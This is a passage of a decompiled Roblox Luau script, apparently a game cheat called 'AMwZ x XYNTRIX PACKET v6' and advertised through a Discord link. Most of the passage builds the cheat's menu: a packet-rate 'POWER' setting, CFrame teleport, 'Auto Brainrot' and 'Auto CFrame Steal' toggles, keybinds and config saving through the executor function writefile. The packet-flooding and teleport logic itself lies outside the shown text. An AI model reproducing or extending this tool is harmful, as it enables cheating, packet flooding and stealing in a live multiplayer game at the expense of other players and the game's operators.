NbWUkBeGji3TvtDCNHIjyc/JYDPfJ6Q54x/b7dYzjoQsqAT6jgYPt1j9+sdZGCwySB7kDPQhP9j0dcb/ZL/eKR6UUljiSapEs6o7K7bRsU8sc/HTMtU8cWxTgZz1y3FchScHj9esZ6ELuk8S008b06yTyMpSYuwMYGcgDODnI79scdcOvZ4x7de6EL3WeOMHraeVZpN6xJEMAbUzjgAZ5J79/36xGypIrMgdQQSpJAI+OOhC1+OvEFSQQQRwQfbrxPJIGOe3x14kkkk5J756EJ+1XqmbVtZR1U9BQUb0tJFSbaGARK4QYDsBxuPuffph69nrHQhf/2Q=="

	local function v215(p35, p36, p37, p38)
		task.spawn(function()
			local v216 = nil
			local v217 = p35
			local v218 = type(v217) == "string"

			if v218 then
				v218 = p35 ~= ""
			end

			local find

			if v218 then
				find = string.find

				if find(string.lower(p35), "%.webp") then
					v216 = "webp non supporte - mets un png/jpg"
					find = "webp non supporte - mets un png/jpg"
				else
					for i = 1, 12 do
						local v221, v222 = v100(p35)
						local v223

						if v221 then
							v223 = v222 ~= "webp"
						else
							v223 = v221
						end

						if v223 then
							local v224

							v224, v216 = t3.value28(v221, v222, p36)

							if v224 then
								p38(v224, "OK")

								return
							end
						else
							if v222 == "webp" then
								v216 = "ce lien est un webp - mets un png/jpg"

								break
							end

							v216 = "lien illisible (essai " .. i .. ")"
						end

						local wait = task.wait
						local v226 = 1 + i

						wait((math.min(v226, 6)))
					end
				end
			else
				find = v216
			end

			if p37 then
				local v227 = t3.value27(p37)
				local v228 = t3.value28(v227, "jpg", p36 .. "fb")

				if v228 then
					p38(v228, v216 or "integre")

					return
				else
					p38(nil, v216 or "aucune image")

					return
				end
			else
				p38(nil, v216 or "aucune image")
			end
		end)
	end
	local function v229()
		if not t3.value18 then
			return
		end

		t3.value18 = false

		if t3.value19 then
			pcall(task.cancel, t3.value19)
		end

		if not t3.value24 then
			return
		end

		pcall(t3.value24, false)
	end

	for i, v in ipairs({ t3.value35, t3.value36, Color3.fromRGB(255, 110, 180) }) do
		local Frame2 = v135("Frame", {
			AnchorPoint = Vector2.new(0.5, 0.5),
			Size = UDim2.fromOffset(230, 230),
			BackgroundColor3 = v,
			BackgroundTransparency = 0.95,
			BorderSizePixel = 0,
			ZIndex = 2
		}, CanvasGroup)

		v135("UICorner", {
			CornerRadius = UDim.new(0, 999)
		}, Frame2)
		t3.value47[i] = Frame2
	end

	t3.value48 = {}

	for i = 1, 16 do
		local Frame2 = v135("Frame", {
			Size = UDim2.fromOffset(i % 3 + 2, i % 3 + 2),
			BackgroundColor3 = t3.value30,
			BorderSizePixel = 0,
			BackgroundTransparency = 1,
			ZIndex = 3
		}, CanvasGroup)

		v135("UICorner", {
			CornerRadius = UDim.new(0, 3)
		}, Frame2)
		t3.value48[i] = {
			f = Frame2,
			x = i * 0.173 % 1,
			sp = i % 5 * 0.02 + 0.04,
			ph = i * 0.37
		}
	end

	local Frame2 = v135("Frame", {
		Size = UDim2.fromOffset(t3.value38, t3.value39),
		BackgroundTransparency = 1,
		ZIndex = 5,
		Active = true
	}, t3.value43)

	t3.value49 = v135("Frame", {
		Position = UDim2.fromOffset(8, 3),
		Size = UDim2.fromOffset(56, 56),
		BackgroundColor3 = t3.value35,
		BackgroundTransparency = 0.7,
		BorderSizePixel = 0,
		ZIndex = 5
	}, Frame2)

	local value49 = t3.value49

	v135("UICorner", {
		CornerRadius = UDim.new(0, 18)
	}, value49)

	local Frame3 = v135("Frame", {
		Position = UDim2.fromOffset(9, 4),
		Size = UDim2.fromOffset(54, 54),
		BackgroundTransparency = 1,
		ZIndex = 5
	}, Frame2)

	v135("UICorner", {
		CornerRadius = UDim.new(0, 18)
	}, Frame3)

	local v238 = v139(Frame3, t3.value30, 1.5, 0.1)

	t3.value50 = v135("UIGradient", {
		Color = ColorSequence.new({ ColorSequenceKeypoint.new(0, t3.value36), ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 120, 190)), ColorSequenceKeypoint.new(1, t3.value36) })
	}, v238)

	local Frame4 = v135("Frame", {
		Position = UDim2.fromOffset(13, 8),
		Size = UDim2.fromOffset(46, 46),
		BackgroundColor3 = t3.value32,
		BorderSizePixel = 0,
		ZIndex = 6
	}, Frame2)

	v135("UICorner", {
		CornerRadius = UDim.new(0, 14)
	}, Frame4)

	local v240 = v139(Frame4, t3.value30, 2, 0)

	t3.value51 = v135("UIGradient", {
		Color = ColorSequence.new({ ColorSequenceKeypoint.new(0, t3.value35), ColorSequenceKeypoint.new(0.5, t3.value36), ColorSequenceKeypoint.new(1, t3.value35) })
	}, v240)
	t3.value52 = v135("ImageLabel", {
		Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
		ImageTransparency = 1,
		ScaleType = Enum.ScaleType.Crop,
		ZIndex = 7
	}, Frame4)

	local value52 = t3.value52

	v135("UICorner", {
		CornerRadius = UDim.new(0, 14)
	}, value52)
	t3.value53 = v135("UIScale", {
		Scale = 1
	}, Frame4)

	local aMwZXXyntrix = v204(Frame2, "AMwZ x XYNTRIX", 74, 10, 130, 22, 15, t3.value30, Enum.Font.GothamBlack)

	aMwZXXyntrix.ZIndex = 6
	t3.value54 = v135("UIGradient", {
		Color = ColorSequence.new({ ColorSequenceKeypoint.new(0, t3.value30), ColorSequenceKeypoint.new(0.5, t3.value36), ColorSequenceKeypoint.new(1, t3.value30) })
	}, aMwZXXyntrix)
	v204(Frame2, "PACKET  -  v6", 74, 33, 130, 14, 10, t3.value31, t3.value37).ZIndex = 6
	t3.value55 = v135("TextButton", {
		Position = UDim2.fromOffset(t3.value38 - 128, 17),
		Size = UDim2.fromOffset(76, 28),
		BackgroundColor3 = t3.value33,
		BackgroundTransparency = 0.1,
		BorderSizePixel = 0,
		Text = "",
		AutoButtonColor = false,
		ZIndex = 7
	}, Frame2)

	local value55 = t3.value55

	v135("UICorner", {
		CornerRadius = UDim.new(0, 14)
	}, value55)
	v144(t3.value55)
	v139(t3.value55, t3.value30, 1, 0.8)
	t3.value56 = v135("Frame", {
		Position = UDim2.fromOffset(10, 10),
		Size = UDim2.fromOffset(8, 8),
		BackgroundColor3 = t3.value30,
		BorderSizePixel = 0,
		ZIndex = 8
	}, t3.value55)

	local value56 = t3.value56

	v135("UICorner", {
		CornerRadius = UDim.new(0, 4)
	}, value56)
	t3.value57 = v204(t3.value55, "ENABLE", 22, 0, 52, 28, 10, t3.value30, t3.value37)
	t3.value57.ZIndex = 8
	t3.value58 = v205(Frame2, "-", 20)

	local value58 = t3.value58
	local value582 = t3.value58
	local value583 = t3.value58
	local uDim22 = UDim2.fromOffset(t3.value38 - 46, 15)
	local uDim23 = UDim2.fromOffset(32, 32)

	value58.Position = uDim22
	value582.Size = uDim23
	value583.ZIndex = 7
	t3.value59 = v135("CanvasGroup", {
		Position = UDim2.fromOffset(0, 0),
		Size = UDim2.fromOffset(t3.value38, t3.value40),
		BackgroundTransparency = 1,
		ZIndex = 4
	}, t3.value43)

	local Frame5 = v135("Frame", {
		Position = UDim2.fromOffset(14, t3.value39 + 1),
		Size = UDim2.fromOffset(t3.value41, 1),
		BackgroundColor3 = t3.value30,
		BorderSizePixel = 0,
		ZIndex = 5
	}, t3.value59)

	v135("UIGradient", {
		Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 1), NumberSequenceKeypoint.new(0.5, 0.55), NumberSequenceKeypoint.new(1, 1) })
	}, Frame5)

	local Frame6 = v135("Frame", {
		Position = UDim2.fromOffset(14, 68),
		Size = UDim2.fromOffset(t3.value41, 32),
		BackgroundColor3 = t3.value32,
		BackgroundTransparency = 0.25,
		BorderSizePixel = 0,
		ZIndex = 5
	}, t3.value59)

	v135("UICorner", {
		CornerRadius = UDim.new(0, 16)
	}, Frame6)
	v139(Frame6, t3.value30, 1, 0.88)
	t3.value60 = t3.value41 / 3
	t3.value61 = v135("Frame", {
		Position = UDim2.fromOffset(3, 3),
		Size = UDim2.fromOffset(t3.value60 - 6, 26),
		BackgroundColor3 = t3.value35,
		BorderSizePixel = 0,
		ZIndex = 5
	}, Frame6)

	local value61 = t3.value61

	v135("UICorner", {
		CornerRadius = UDim.new(0, 13)
	}, value61)
	v135("UIGradient", {
		Color = ColorSequence.new(t3.value35, t3.value36),
		Rotation = 20
	}, t3.value61)
	t3.value62 = {}
	t3.value63 = {}

	local Frame7 = v135("Frame", {
		Position = UDim2.fromOffset(14, n3),
		Size = UDim2.fromOffset(t3.value41, n2),
		BackgroundTransparency = 1,
		ClipsDescendants = true,
		ZIndex = 5
	}, t3.value59)
	local v254, v255, v256 = ipairs({ "MAIN", "AUTO", "SETTINGS" })

	while true do
		local v257

		v256, v257 = v254(v255, v256)

		if not v256 then
			break
		end

		local Frame8 = v135("Frame", {
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			Visible = v256 == 1,
			ZIndex = 5
		}, Frame7)

		t3.value63[v256] = Frame8

		local s3 = "TextButton"
		local s4 = "Position"
		local uDim24 = UDim2.fromOffset((v256 - 1) * t3.value60, 0)
		local s5 = "Size"
		local uDim25 = UDim2.fromOffset(t3.value60, 32)
		local s6 = "BackgroundTransparency"
		local n8 = 1
		local s7 = "Text"
		local s8 = "Font"
		local value37 = t3.value37
		local s9 = "TextSize"
		local n9 = 11
		local s10 = "TextColor3"
		local v272 = v256 == 1

		if v272 then
			v272 = t3.value30
		end

		local v273 = v135(s3, {
			[s4] = uDim24,
			[s5] = uDim25,
			[s6] = n8,
			[s7] = v257,
			[s8] = value37,
			[s9] = n9,
			[s10] = v272 or t3.value31,
			AutoButtonColor = false,
			ZIndex = 6
		}, Frame6)

		t3.value62[v256] = v273
	end

	t3.value64 = 1

	function t3.value65(p39)
		if p39 ~= t3.value64 then
			local v274 = t3.value64 < p39 and 1 or -1

			for i, v in ipairs(t3.value63) do
				if i ~= p39 then
					v.Visible = false
				end
			end

			t3.value63[p39].Position = UDim2.fromOffset(v274 * 40, 0)
			t3.value63[p39].Visible = true
			v207(t3.value63[p39], 0.32, {
				Position = UDim2.fromOffset(0, 0)
			}, Enum.EasingStyle.Quint)

			local v277 = v207
			local value612 = t3.value61
			local uDim24 = UDim2.fromOffset
			local value60 = t3.value60

			v277(value612, 0.35, {
				Position = uDim24(3 + (p39 - 1) * value60, 3)
			}, Enum.EasingStyle.Back)

			for i, v in ipairs(t3.value62) do
				local v283 = v207
				local s11 = "TextColor3"
				local v285 = i == p39
				local n10 = 0.2

				if v285 then
					v285 = t3.value30
				end

				v283(v, n10, {
					[s11] = v285 or t3.value31
				})
			end
		end
	end

	for i, v in ipairs(t3.value62) do
		v.Activated:Connect(function()
			t3.value65(i)
		end)
	end

	local function v289(p40, p41, p42, p43, p44)
		local Frame8 = v135("Frame", {
			Position = UDim2.fromOffset(p41, p42),
			Size = UDim2.fromOffset(p43, p44),
			BackgroundColor3 = t3.value32,
			BackgroundTransparency = 0.5,
			BorderSizePixel = 0,
			ZIndex = 6
		}, p40)

		v135("UICorner", {
			CornerRadius = UDim.new(0, 14)
		}, Frame8)
		v139(Frame8, t3.value30, 1, 0.88)

		return Frame8
	end
	local function v291(p45, p46, p47, p48, p49, p50, p51, p52, p53, p54)
		local v292 = v204(p45, p46, p47, p48, p49, p50, p51, p52, p53, p54)

		v292.ZIndex = 8

		return v292
	end

	t3.value66 = {}

	local v293 = t3.value63[1]

	t3.value67 = v135("TextButton", {
		Size = UDim2.fromOffset(t3.value41, 74),
		BackgroundColor3 = t3.value33,
		AutoButtonColor = false,
		Text = "",
		ClipsDescendants = true,
		ZIndex = 6
	}, v293)

	local value67 = t3.value67

	v135("UICorner", {
		CornerRadius = UDim.new(0, 18)
	}, value67)
	v135("UIGradient", {
		Rotation = 90,
		Color = ColorSequence.new(Color3.fromRGB(255, 255, 255), Color3.fromRGB(190, 190, 200))
	}, t3.value67)
	t3.value68 = v139(t3.value67, t3.value30, 1.5, 0.5)
	v144(t3.value67)
	t3.value69 = v291(t3.value67, "ACTIVATE", 18, 12, t3.value41 - 100, 28, 23, t3.value30, Enum.Font.GothamBlack)
	t3.value70 = v291(t3.value67, "", 18, 44, t3.value41 - 100, 16, 11, t3.value30, t3.value37)
	t3.value70.TextTransparency = 0.15
	t3.value71 = v135("Frame", {
		Position = UDim2.fromOffset(t3.value41 - 68, 14),
		Size = UDim2.fromOffset(46, 46),
		BackgroundTransparency = 1,
		ZIndex = 8
	}, t3.value67)

	local value71 = t3.value71

	v135("UICorner", {
		CornerRadius = UDim.new(0, 23)
	}, value71)
	v139(t3.value71, t3.value30, 3, 0.1)
	t3.value72 = v135("Frame", {
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromOffset(16, 16),
		BackgroundColor3 = t3.value30,
		BorderSizePixel = 0,
		ZIndex = 9
	}, t3.value71)

	local value72 = t3.value72

	v135("UICorner", {
		CornerRadius = UDim.new(0, 8)
	}, value72)
	t3.value73 = v135("Frame", {
		Size = UDim2.new(0, 40, 1.8, 0),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(-0.2, 0.5),
		BackgroundColor3 = t3.value30,
		BackgroundTransparency = 0.8,
		BorderSizePixel = 0,
		Rotation = 18,
		ZIndex = 7
	}, t3.value67)

	local v297 = v289(v293, 0, 82, t3.value41, 38)

	t3.value74 = v135("Frame", {
		Position = UDim2.fromOffset(3, 3),
		Size = UDim2.fromOffset(t3.value41 / 3 - 6, 32),
		BackgroundColor3 = t3.value35,
		BorderSizePixel = 0,
		ZIndex = 7
	}, v297)

	local value74 = t3.value74

	v135("UICorner", {
		CornerRadius = UDim.new(0, 12)
	}, value74)
	v135("UIGradient", {
		Color = ColorSequence.new(t3.value35, t3.value36),
		Rotation = 20
	}, t3.value74)
	t3.value75 = { t3.value11, t3.value12, t3.value13 }
	t3.value76 = {}

	local function v299(p55, p56, p57, p58, p59, p60)
		local v300 = v289(p55, 0, p56, t3.value41, 38)

		v204(v300, p57, 14, 3, t3.value41 - 90, 18, 12, t3.value30, t3.value37, nil).ZIndex = 8
		v291(v300, p58, 14, 20, t3.value41 - 90, 14, 9, t3.value31, Enum.Font.Gotham)

		local Frame8 = v135("Frame", {
			Position = UDim2.fromOffset(t3.value41 - 58, 9),
			Size = UDim2.fromOffset(44, 20),
			BackgroundColor3 = Color3.fromRGB(46, 46, 62),
			BorderSizePixel = 0,
			ZIndex = 8
		}, v300)

		v135("UICorner", {
			CornerRadius = UDim.new(0, 10)
		}, Frame8)

		local Frame9 = v135("Frame", {
			Position = UDim2.fromOffset(3, 3),
			Size = UDim2.fromOffset(14, 14),
			BackgroundColor3 = t3.value30,
			BorderSizePixel = 0,
			ZIndex = 9
		}, Frame8)

		v135("UICorner", {
			CornerRadius = UDim.new(0, 7)
		}, Frame9)

		local function v303()
			local v304 = p59()

			v207(Frame8, 0.2, {
				BackgroundColor3 = v304 and t3.value33 or Color3.fromRGB(46, 46, 62)
			})
			v207(Frame9, 0.25, {
				Position = v304 and UDim2.fromOffset(27, 3) or UDim2.fromOffset(3, 3)
			}, Enum.EasingStyle.Back)
		end

		v135("TextButton", {
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			Text = "",
			ZIndex = 10
		}, v300).Activated:Connect(function()
			p60(not p59())
			v303()

			local function v305()
				if not writefile then
					return
				end

				writefile(t3.value6, t3.value4:JSONEncode({
					Power = t3.value16.power,
					Keybind = t3.value16.key,
					Scale = t3.value16.scale,
					Image = t3.value16.bg,
					Locked = t3.value16.locked,
					Mode = t3.value16.mode,
					CFrameOn = t3.value16.cframeOn,
					CFrameStud = t3.value16.cframeStud,
					CFrameTime = t3.value16.cframeTime,
					CFrameKey = t3.value16.cframeKey,
					AutoBrainrot = t3.value16.autoBrainrot,
					AutoCFrameSteal = t3.value16.autoCFrameSteal
				}))
			end

			pcall(v305)
		end)
		v303()

		local v306 = #t3.value66 + 1

		t3.value66[v306] = v303

		return v303
	end
	local function v307(p61, p62, p63, p64, p65)
		local TextBox = v135("TextBox", {
			Position = UDim2.fromOffset(p62, p63),
			Size = UDim2.fromOffset(p64, 28),
			BackgroundColor3 = Color3.fromRGB(8, 8, 16),
			BackgroundTransparency = 0.2,
			Text = p65,
			TextColor3 = t3.value30,
			Font = t3.value37,
			TextSize = 13,
			ClearTextOnFocus = false,
			ZIndex = 8
		}, p61)

		v135("UICorner", {
			CornerRadius = UDim.new(0, 9)
		}, TextBox)
		v139(TextBox, t3.value30, 1, 0.88)

		return TextBox
	end

	for i, v in ipairs(t3.value75) do
		local TextButton = v135("TextButton", {
			Position = UDim2.fromOffset((i - 1) * t3.value41 / 3, 0),
			Size = UDim2.fromOffset(t3.value41 / 3, 38),
			BackgroundTransparency = 1,
			Text = string.upper(v),
			Font = t3.value37,
			TextSize = 12,
			TextColor3 = t3.value30,
			AutoButtonColor = false,
			ZIndex = 8
		}, v297)

		t3.value76[v] = TextButton
	end

	local v312 = v289(v293, 0, 128, t3.value41, 66)

	v291(v312, "POWER", 14, 7, 80, 14, 10, t3.value31, t3.value37)
	v291(v312, "packets / 0.05s", t3.value41 - 134, 7, 120, 14, 10, t3.value31, Enum.Font.Gotham, Enum.TextXAlignment.Right)
	t3.value77 = v135("TextBox", {
		Position = UDim2.fromOffset(14, 20),
		Size = UDim2.fromOffset(t3.value41 - 28, 30),
		BackgroundTransparency = 1,
		Text = "",
		ClearTextOnFocus = false,
		TextColor3 = t3.value30,
		Font = Enum.Font.GothamBlack,
		TextSize = 25,
		TextXAlignment = Enum.TextXAlignment.Left,
		ZIndex = 8
	}, v312)

	local Frame8 = v135("Frame", {
		Position = UDim2.fromOffset(14, 54),
		Size = UDim2.fromOffset(t3.value41 - 28, 5),
		BackgroundColor3 = Color3.fromRGB(40, 40, 58),
		BorderSizePixel = 0,
		ZIndex = 8
	}, v312)

	v135("UICorner", {
		CornerRadius = UDim.new(0, 3)
	}, Frame8)
	t3.value78 = v135("Frame", {
		Size = UDim2.fromScale(0.5, 1),
		BackgroundColor3 = t3.value36,
		BorderSizePixel = 0,
		ZIndex = 9
	}, Frame8)

	local value78 = t3.value78

	v135("UICorner", {
		CornerRadius = UDim.new(0, 3)
	}, value78)
	v135("UIGradient", {
		Color = ColorSequence.new(t3.value35, t3.value36)
	}, t3.value78)
	t3.value16.cframeOn = false

	local v315 = t3.value63[2]

	t3.value79 = v299(v315, 0, "CFrame teleport", "saute vers l\'avant quand tu marches", function()
		return t3.value16.cframeOn
	end, function(p66)
		t3.value16.cframeOn = p66
	end)
	v299(v315, 44, "Auto Brainrot", "ON automatiquement quand tu portes un brainrot", function()
		return t3.value16.autoBrainrot
	end, function(p67)
		t3.value16.autoBrainrot = p67
	end)
	v299(v315, 88, "Auto CFrame Steal", "active le CFrame quand tu portes", function()
		return t3.value16.autoCFrameSteal
	end, function(p68)
		t3.value16.autoCFrameSteal = p68
	end)

	local v316 = v289(v315, 0, 134, t3.value41, 56)

	v204(v316, "STUDS", 14, 5, 60, 14, 10, t3.value31, t3.value37, nil).ZIndex = 8

	local v317 = (t3.value41 - 40) / 2
	local cframeStud = t3.value16.cframeStud

	t3.value80 = v307(v316, 14, 22, v317, (tostring(cframeStud)))
	v291(v316, "DELAY (s)", 26 + (t3.value41 - 40) / 2, 5, 80, 14, 10, t3.value31, t3.value37)

	local v319 = 26 + (t3.value41 - 40) / 2
	local v320 = (t3.value41 - 40) / 2
	local cframeTime = t3.value16.cframeTime

	t3.value81 = v307(v316, v319, 22, v320, (tostring(cframeTime)))
	t3.value80.FocusLost:Connect(function()
		local Text = t3.value80.Text
		local v323 = tonumber(Text)

		if v323 then
			t3.value16.cframeStud = math.clamp(v323, 1, 50)
		end

		local value80 = t3.value80
		local cframeStud2 = t3.value16.cframeStud

		value80.Text = tostring(cframeStud2)

		local function v326()
			if not writefile then
				return
			end

			writefile(t3.value6, t3.value4:JSONEncode({
				Power = t3.value16.power,
				Keybind = t3.value16.key,
				Scale = t3.value16.scale,
				Image = t3.value16.bg,
				Locked = t3.value16.locked,
				Mode = t3.value16.mode,
				CFrameOn = t3.value16.cframeOn,
				CFrameStud = t3.value16.cframeStud,
				CFrameTime = t3.value16.cframeTime,
				CFrameKey = t3.value16.cframeKey,
				AutoBrainrot = t3.value16.autoBrainrot,
				AutoCFrameSteal = t3.value16.autoCFrameSteal
			}))
		end

		pcall(v326)
	end)
	t3.value81.FocusLost:Connect(function()
		local Text = t3.value81.Text
		local v328 = tonumber(Text)

		if v328 then
			t3.value16.cframeTime = math.clamp(v328, 0.01, 1)
		end

		local value81 = t3.value81
		local cframeTime2 = t3.value16.cframeTime

		value81.Text = tostring(cframeTime2)

		local function v331()
			if not writefile then
				return
			end

			writefile(t3.value6, t3.value4:JSONEncode({
				Power = t3.value16.power,
				Keybind = t3.value16.key,
				Scale = t3.value16.scale,
				Image = t3.value16.bg,
				Locked = t3.value16.locked,
				Mode = t3.value16.mode,
				CFrameOn = t3.value16.cframeOn,
				CFrameStud = t3.value16.cframeStud,
				CFrameTime = t3.value16.cframeTime,
				CFrameKey = t3.value16.cframeKey,
				AutoBrainrot = t3.value16.autoBrainrot,
				AutoCFrameSteal = t3.value16.autoCFrameSteal
			}))
		end

		pcall(v331)
	end)

	local v332 = t3.value63[3]
	local v333 = v289(v332, 0, 0, t3.value41, 54)

	v291(v333, "TOGGLE KEY", 14, 5, 100, 14, 10, t3.value31, t3.value37)
	t3.value82 = v205(v333, t3.value16.key, 12)

	local value82 = t3.value82
	local value822 = t3.value82
	local value823 = t3.value82
	local uDim24 = UDim2.fromOffset(14, 20)
	local uDim25 = UDim2.fromOffset((t3.value41 - 40) / 2, 28)

	value82.Position = uDim24
	value822.Size = uDim25
	value823.ZIndex = 8
	v291(v333, "CFRAME KEY", 26 + (t3.value41 - 40) / 2, 5, 100, 14, 10, t3.value31, t3.value37)
	t3.value83 = v205(v333, t3.value16.cframeKey, 12)

	local value83 = t3.value83
	local value832 = t3.value83
	local value833 = t3.value83
	local uDim26 = UDim2.fromOffset(26 + (t3.value41 - 40) / 2, 20)
	local uDim27 = UDim2.fromOffset((t3.value41 - 40) / 2, 28)

	value83.Position = uDim26
	value832.Size = uDim27
	value833.ZIndex = 8

	local v344 = v289(v332, 0, 60, t3.value41, 54)

	v291(v344, "WINDOW SIZE", 14, 5, 120, 14, 10, t3.value31, t3.value37)
	t3.value84 = v291(v344, "100%", t3.value41 - 74, 5, 60, 14, 11, t3.value30, t3.value37, Enum.TextXAlignment.Right)
	t3.value85 = v135("Frame", {
		Position = UDim2.fromOffset(14, 34),
		Size = UDim2.fromOffset(t3.value41 - 28, 8),
		BackgroundColor3 = Color3.fromRGB(40, 40, 58),
		BorderSizePixel = 0,
		ZIndex = 8
	}, v344)

	local value85 = t3.value85

	v135("UICorner", {
		CornerRadius = UDim.new(0, 4)
	}, value85)
	t3.value86 = v135("Frame", {
		Size = UDim2.fromScale(0.5, 1),
		BackgroundColor3 = t3.value36,
		BorderSizePixel = 0,
		ZIndex = 9
	}, t3.value85)

	local value86 = t3.value86

	v135("UICorner", {
		CornerRadius = UDim.new(0, 4)
	}, value86)
	v135("UIGradient", {
		Color = ColorSequence.new(t3.value35, t3.value36)
	}, t3.value86)
	t3.value87 = v135("Frame", {
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromOffset(18, 18),
		BackgroundColor3 = t3.value30,
		BorderSizePixel = 0,
		ZIndex = 10
	}, t3.value85)

	local value87 = t3.value87

	v135("UICorner", {
		CornerRadius = UDim.new(0, 9)
	}, value87)

	local TextButton = v135("TextButton", {
		Position = UDim2.fromOffset(-10, -12),
		Size = UDim2.new(1, 20, 1, 24),
		BackgroundTransparency = 1,
		Text = "",
		ZIndex = 11
	}, t3.value85)

	v299(v332, 120, "Verrouiller la fenetre", "empeche de la deplacer", function()
		return t3.value16.locked
	end, function(p69)
		t3.value16.locked = p69
	end)
	t3.value88 = v205(v332, "SAVE CONFIG", 12)

	local value88 = t3.value88
	local value882 = t3.value88
	local value883 = t3.value88
	local uDim28 = UDim2.fromOffset(0, 164)
	local uDim29 = UDim2.fromOffset(t3.value41, 30)

	value88.Position = uDim28
	value882.Size = uDim29
	value883.ZIndex = 8
	t3.value88.BackgroundColor3 = t3.value35
	t3.value88.Activated:Connect(function()
		local function v354()
			if not writefile then
				return
			end

			writefile(t3.value6, t3.value4:JSONEncode({
				Power = t3.value16.power,
				Keybind = t3.value16.key,
				Scale = t3.value16.scale,
				Image = t3.value16.bg,
				Locked = t3.value16.locked,
				Mode = t3.value16.mode,
				CFrameOn = t3.value16.cframeOn,
				CFrameStud = t3.value16.cframeStud,
				CFrameTime = t3.value16.cframeTime,
				CFrameKey = t3.value16.cframeKey,
				AutoBrainrot = t3.value16.autoBrainrot,
				AutoCFrameSteal = t3.value16.autoCFrameSteal
			}))
		end

		pcall(v354)
		t3.value88.Text = "SAVED"
		task.delay(1.2, function()
			t3.value88.Text = "SAVE CONFIG"
		end)
	end)
	t3.value89 = nil
	t3.value90 = nil
	t3.value91 = nil

	function t3.value92(p70)
		pcall(function()
			if t3.value89 then
				t3.value89:Destroy()
				t3.value89 = nil
			else
			end

			local Head = p70

			if not Head then
				if Head then
					t3.value89 = v135("BillboardGui", {
						Name = "AMwZ_PK_Tag",
						Adornee = Head,
						Size = UDim2.fromOffset(220, 26),
						StudsOffset = Vector3.new(0, 2.8, 0),
						AlwaysOnTop = true,
						ResetOnSpawn = false,
						LightInfluence = 0,
						MaxDistance = 100000
					}, t3.value42)
					t3.value90 = v135("TextLabel", {
						Size = UDim2.fromScale(1, 1),
						BackgroundTransparency = 1,
						Text = "discord.gg/xyntrix",
						Font = Enum.Font.GothamBlack,
						TextSize = 19,
						TextColor3 = t3.value30,
						ZIndex = 2
					}, t3.value89)
					v135("UIStroke", {
						Color = Color3.new(0, 0, 0),
						Thickness = 2,
						Transparency = 0.25
					}, t3.value90)
					t3.value91 = v135("UIGradient", {
						Color = ColorSequence.new({ ColorSequenceKeypoint.new(0, t3.value35), ColorSequenceKeypoint.new(0.5, t3.value30), ColorSequenceKeypoint.new(1, t3.value36) })
					}, t3.value90)
				end

				return
			end

			Head = p70:FindFirstChild("Head") or p70:WaitForChild("Head", 5)

			if Head then
				t3.value89 = v135("BillboardGui", {
					Name = "AMwZ_PK_Tag",
					Adornee = Head,
					Size = UDim2.fromOffset(220, 26),
					StudsOffset = Vector3.new(0, 2.8, 0),
					AlwaysOnTop = true,
					ResetOnSpawn = false,
					LightInfluence = 0,
					MaxDistance = 100000
				}, t3.value42)
				t3.value90 = v135("TextLabel", {
					Size = UDim2.fromScale(1, 1),
					BackgroundTransparency = 1,
					Text = "discord.gg/xyntrix",
					Font = Enum.Font.GothamBlack,
					TextSize = 19,
					TextColor3 = t3.value30,
					ZIndex = 2
				}, t3.value89)
				v135("UIStroke", {
					Color = Color3.new(0, 0, 0),
					Thickness = 2,
					Transparency = 0.25
				}, t3.value90)
				t3.value91 = v135("UIGradient", {
					Color = ColorSequence.new({ ColorSequenceKeypoint.new(0, t3.value35), ColorSequenceKeypoint.new(0.5, t3.value30), ColorSequenceKeypoint.new(1, t3.value36) })
				}, t3.value90)
			end
		end)
	end

	task.spawn(function()
		t3.value92(t3.value5.Character)
	end)
	v213(t3.value5.CharacterAdded:Connect(function(character)
		task.spawn(t3.value92, character)
	end))

	function t3.value93()
		local v356 = t3.value17()

		t3.value70.Text = (t3.value18 and "packets ON  -  " or "") .. t3.value16.mode .. "  [" .. t3.value16.key .. "]"

		local value782 = t3.value78
		local uDim210 = UDim2.fromScale
		local v359 = v356 / 150000

		value782.Size = uDim210(math.clamp(v359, 0.02, 1), 1)
	end
	function t3.value94()
		local v360 = v207
		local value672 = t3.value67
		local value18 = t3.value18

		if value18 then
			value18 = t3.value34
		end

		v360(value672, 0.25, {
			BackgroundColor3 = value18 or t3.value33
		})
		v207(t3.value68, 0.25, {
			Transparency = t3.value18 and 0.1 or 0.5
		})

		local v363 = v207
		local value552 = t3.value55
		local value182 = t3.value18

		if value182 then
			value182 = t3.value34
		end

		v363(value552, 0.25, {
			BackgroundColor3 = value182 or t3.value33
		})

		local v366 = v207
		local value722 = t3.value72
		local n11 = 0.3
		local value183 = t3.value18

		if not value183 then
			v366(value722, n11, {
				Size = value183 or UDim2.fromOffset(16, 16)
			}, Enum.EasingStyle.Back)
			t3.value57.Text = t3.value18 and "DISABLE" or "ENABLE"
			t3.value69.Text = t3.value18 and "DEACTIVATE" or "ACTIVATE"

			return
		end

		value183 = UDim2.fromOffset(26, 26)
		v366(value722, n11, {
			Size = value183 or UDim2.fromOffset(16, 16)
		}, Enum.EasingStyle.Back)
		t3.value57.Text = t3.value18 and "DISABLE" or "ENABLE"
		t3.value69.Text = t3.value18 and "DEACTIVATE" or "ACTIVATE"
	end
	function t3.value95(p71)
		if p71 then
			t3.value25()
		else
			if not t3.value18 then
				t3.value93()
				t3.value94()

				return
			end

			t3.value18 = false

			if t3.value19 then
				pcall(task.cancel, t3.value19)
			end

			if not t3.value24 then
				t3.value93()
				t3.value94()

				return
			end

			pcall(t3.value24, false)
		end

		t3.value93()
		t3.value94()
	end
	function t3.value24()
		t3.value93()
		t3.value94()
		pcall(t3.value79)

		for _, v in ipairs(t3.value66) do
			pcall(v)
		end
	end

	t3.value67.Activated:Connect(function()
		t3.value95(not t3.value18)
	end)
	t3.value55.Activated:Connect(function()
		t3.value95(not t3.value18)
	end)

	local function v372(p72)
		local ipairs_ = ipairs
		local n12 = 1

		for k, v in ipairs_(t3.value75) do
			if v == t3.value16.mode then
				ipairs_ = k
			else
				local v377 = n12
			end

			v207(t3.value76[v], 0.2, {
